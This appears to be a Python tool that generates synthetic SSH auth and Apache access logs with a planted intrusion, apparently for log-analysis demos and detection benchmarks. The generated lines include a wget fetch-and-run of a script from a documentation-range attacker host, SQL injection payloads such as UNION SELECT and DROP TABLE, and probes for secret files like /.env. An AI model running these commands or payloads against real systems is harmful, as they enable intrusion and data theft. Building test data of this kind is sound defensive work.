"""Generate realistic synthetic logs with a planted attack, for demos and benchmarks.

    python tools/gen_logs.py auth   --lines 100000 -o samples/auth.log
    python tools/gen_logs.py apache --lines 100000 -o samples/access.log

auth.log story: a week of normal logins, cron jobs and internet SSH noise, plus
a brute-force attack from 203.0.113.77 on 2026-11-28 that ends in a successful
login as `backup` followed by suspicious sudo commands.

access.log story: normal site traffic, a vulnerability scanner (198.51.100.23)
probing /wp-login.php, /.env, ... and a SQL-injection attempt from 192.0.2.66.

All "external" IPs come from the documentation ranges (RFC 5737), never real hosts.
"""

from __future__ import annotations

import argparse
import random
import sys
from datetime import datetime, timedelta
from pathlib import Path

START = datetime(2026, 11, 24)
SPAN = timedelta(days=7)
OFFICE = [f"10.20.1.{i}" for i in range(10, 40)]
STAFF = ["irene", "farrell", "iglesias", "andres", "deploy"]
BOT_USERS = ["root", "admin", "test", "oracle", "ubuntu", "guest", "user", "postgres", "git", "pi",
             "ftpuser", "support", "mysql", "nagios", "hadoop"]
ATTACKER = "203.0.113.77"
SCANNER = "198.51.100.23"
SQLI = "192.0.2.66"


def noise_ip(rng):
    return f"{rng.choice(['192.0.2', '198.51.100', '203.0.113'])}.{rng.randint(1, 254)}"


# ---------------------------------------------------------------------- auth
def gen_auth(n, seed=7, host="web-01"):
    rng = random.Random(seed)
    ev = []  # (time, body)
    pid = [3000]

    def next_pid():
        pid[0] += rng.randint(1, 40)
        return pid[0]

    def rand_time():
        return START + timedelta(seconds=rng.randint(0, int(SPAN.total_seconds()) - 1))

    # --- the attack (~4% of lines), Nov 28 02:10 onwards
    t = datetime(2026, 11, 28, 2, 10, 0)
    for _ in range(max(40, n // 75)):
        p, port = next_pid(), rng.randint(30000, 65000)
        user = rng.choice(["root", "admin", "backup", "root", "root"])
        ev.append((t, f"sshd[{p}]: Failed password for {user} from {ATTACKER} port {port} ssh2"))
        t += timedelta(seconds=rng.choice([1, 1, 2, 3]))
    p = next_pid()
    ev.append((t, f"sshd[{p}]: Accepted password for backup from {ATTACKER} port 50022 ssh2"))
    ev.append((t, f"sshd[{p}]: pam_unix(sshd:session): session opened for user backup by (uid=0)"))
    for cmd in ["/usr/bin/id", "/usr/bin/wget http://203.0.113.77/x.sh -O /tmp/x.sh",
                "/bin/chmod +x /tmp/x.sh", "/tmp/x.sh", "/usr/bin/crontab -l"]:
        t += timedelta(seconds=rng.randint(5, 40))
        ev.append((t, f"sudo:   backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND={cmd}"))
    t += timedelta(minutes=12)
    ev.append((t, f"sshd[{p}]: pam_unix(sshd:session): session closed for user backup"))

    # --- fill the rest with normal activity and noise
    while len(ev) < n:
        r = rng.random()
        t = rand_time()
        if r < 0.10:  # staff login session
            u, ip, p, port = rng.choice(STAFF), rng.choice(OFFICE), next_pid(), rng.randint(40000, 60000)
            ev.append((t, f"sshd[{p}]: Accepted publickey for {u} from {ip} port {port} ssh2"))
            ev.append((t, f"sshd[{p}]: pam_unix(sshd:session): session opened for user {u} by (uid=0)"))
            if u == "deploy" and rng.random() < 0.6:
                ev.append((t + timedelta(seconds=30),
                           "sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; "
                           "COMMAND=/usr/bin/systemctl restart nginx"))
            ev.append((t + timedelta(minutes=rng.randint(2, 90)),
                       f"sshd[{p}]: pam_unix(sshd:session): session closed for user {u}"))
        elif r < 0.30:  # cron
            p = next_pid()
            ev.append((t, f"CRON[{p}]: pam_unix(cron:session): session opened for user root by (uid=0)"))
            ev.append((t + timedelta(seconds=1), f"CRON[{p}]: pam_unix(cron:session): session closed for user root"))
        elif r < 0.33:  # staff typo
            u, ip, p = rng.choice(STAFF), rng.choice(OFFICE), next_pid()
            ev.append((t, f"sshd[{p}]: Failed password for {u} from {ip} port {rng.randint(40000, 60000)} ssh2"))
        else:  # internet background noise: a few guesses per bot
            ip, user = noise_ip(rng), rng.choice(BOT_USERS)
            for _ in range(rng.randint(1, 3)):
                p, port = next_pid(), rng.randint(30000, 65000)
                if user == "root":
                    ev.append((t, f"sshd[{p}]: Failed password for root from {ip} port {port} ssh2"))
                else:
                    ev.append((t, f"sshd[{p}]: Invalid user {user} from {ip} port {port}"))
                    ev.append((t, f"sshd[{p}]: Failed password for invalid user {user} from {ip} port {port} ssh2"))
                ev.append((t + timedelta(seconds=1),
                           f"sshd[{p}]: Connection closed by {'authenticating' if user == 'root' else 'invalid'} "
                           f"user {user} {ip} port {port} [preauth]"))
                t += timedelta(seconds=rng.randint(2, 20))

    ev.sort(key=lambda e: e[0])
    for t, body in ev:
        yield f"{t:%b} {t.day:>2} {t:%H:%M:%S} {host} {body}"


# -------------------------------------------------------------------- apache
PAGES = ["/", "/index.html", "/about", "/products", "/products?id={}", "/cart", "/login", "/static/app.js",
         "/static/style.css", "/img/logo.png", "/api/items?page={}", "/search?q={}"]
WORDS = ["laptop", "kopi", "batik", "sepatu", "headset", "monitor", "keyboard"]
UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36",
       "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
       "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"]
PROBES = ["/wp-login.php", "/.env", "/.git/config", "/phpmyadmin/", "/admin.php", "/xmlrpc.php",
          "/config.php.bak", "/server-status", "/actuator/env", "/cgi-bin/luci"]
SQLI_PATHS = ["/products?id=1%27%20OR%20%271%27=%271", "/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users",
              "/search?q=%27;%20DROP%20TABLE%20users;--", "/products?id=1%20AND%20SLEEP(5)"]


def gen_apache(n, seed=11):
    rng = random.Random(seed)
    ev = []

    def line(t, ip, method, path, status, size, ua, ref="-"):
        return (t, f'{ip} - - [{t:%d/%b/%Y:%H:%M:%S} +0700] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"')

    t = datetime(2026, 11, 27, 22, 40, 0)
    for _ in range(max(30, n // 100)):
        ev.append(line(t, SCANNER, "GET", rng.choice(PROBES), 404, rng.randint(150, 400), "Mozilla/5.0 zgrab/0.x"))
        t += timedelta(seconds=rng.choice([0, 1, 1, 2]))
    t = datetime(2026, 11, 29, 14, 5, 0)
    for _ in range(max(10, n // 1000)):
        ev.append(line(t, SQLI, "GET", rng.choice(SQLI_PATHS), rng.choice([500, 500, 200, 403]),
                       rng.randint(200, 5000), "sqlmap/1.8.11#stable (https://sqlmap.org)"))
        t += timedelta(seconds=rng.randint(1, 6))

    clients = [f"10.20.{rng.randint(1, 5)}.{rng.randint(2, 250)}" for _ in range(300)] + \
              [noise_ip(rng) for _ in range(200)]
    while len(ev) < n:
        t = START + timedelta(seconds=rng.randint(0, int(SPAN.total_seconds()) - 1))
        page = rng.choice(PAGES).format(rng.choice([rng.randint(1, 500), rng.choice(WORDS)]))
        r = rng.random()
        status = 200 if r < 0.82 else 304 if r < 0.92 else 404 if r < 0.98 else 500
        method = "POST" if page in ("/login", "/cart") and rng.random() < 0.5 else "GET"
        size = 0 if status == 304 else rng.randint(300, 90000)
        ev.append(line(t, rng.choice(clients), method, page, status, size, rng.choice(UAS),
                       rng.choice(["-", "https://www.google.com/", "https://shop.example/"])))
    ev.sort(key=lambda e: e[0])
    for _, text in ev:
        yield text


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("kind", choices=["auth", "apache"])
    ap.add_argument("--lines", type=int, default=50000)
    ap.add_argument("--seed", type=int, default=None)
    ap.add_argument("-o", "--output", default="-")
    a = ap.parse_args(argv)
    gen = gen_auth(a.lines, a.seed if a.seed is not None else 7) if a.kind == "auth" else \
        gen_apache(a.lines, a.seed if a.seed is not None else 11)
    if a.output != "-":
        Path(a.output).parent.mkdir(parents=True, exist_ok=True)
    out = sys.stdout if a.output == "-" else open(a.output, "w", encoding="utf-8")
    for ln in gen:
        out.write(ln + "\n")
    if out is not sys.stdout:
        out.close()


if __name__ == "__main__":
    main()